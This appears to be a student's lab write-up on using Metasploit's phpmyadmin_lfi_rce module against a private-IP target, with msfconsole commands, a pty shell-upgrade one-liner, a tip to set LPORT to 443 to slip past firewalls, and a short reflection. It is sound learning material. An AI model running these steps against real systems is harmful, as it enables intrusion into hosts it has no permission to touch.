# Usage

```search <phpmyadmin>```: Search for modules 

```grep <2018> search <phpmyadmin>```: Filter search for specific disclosure years

```use <exploit/multi/http/phpmyadmin_lfi_rce>```: Choose a module to work with

<img width="741" height="126" alt="image" src="https://github.com/user-attachments/assets/7a853b68-3062-46f8-9061-ae5d6a94ac21" />



```options```: display all options for module, check all required settings

```set <RHOSTS> <10.0.5.28>```: Set a setting to a value (here I am setting Remote Hosts to my target's IP 

```exploit```: Runs the exploit

<img width="1002" height="413" alt="image" src="https://github.com/user-attachments/assets/481942c1-02ef-4748-9501-3faa81a98f41" />


- Setting the LPORT to 443 is important because many firewalls block metasploits default port 4444, sysadmins typically allow ports like 443 or 22.

- Once a shell is created typing ```python3 -c 'import pty;pty.spawn("/bin/bash")'``` creates a usable terminal for you to execute commands in.


# Reflection

Metasploit makes it really easy to automate attacks especially if a site or service is using outdated versions of their programs. I ran into some bumps and actually chose to use this module for my first try, except I didnt set the LPORT to 443 and instead left it as 4444. The reverse TCP connection didnt work and so I ended up going down a rabbit hole trying every phpmyadmin module and many different apache exploits. I eventually figured out what to do and got it working. 

Hand crafted exploits are definitely harder but you're there for the whole process so you know if the exploit simply doesnt work or if its another issue. I just had problems troubleshooting because it's almost too easy which makes it hard to have a deeper level of understanding about the exploits you're using. 
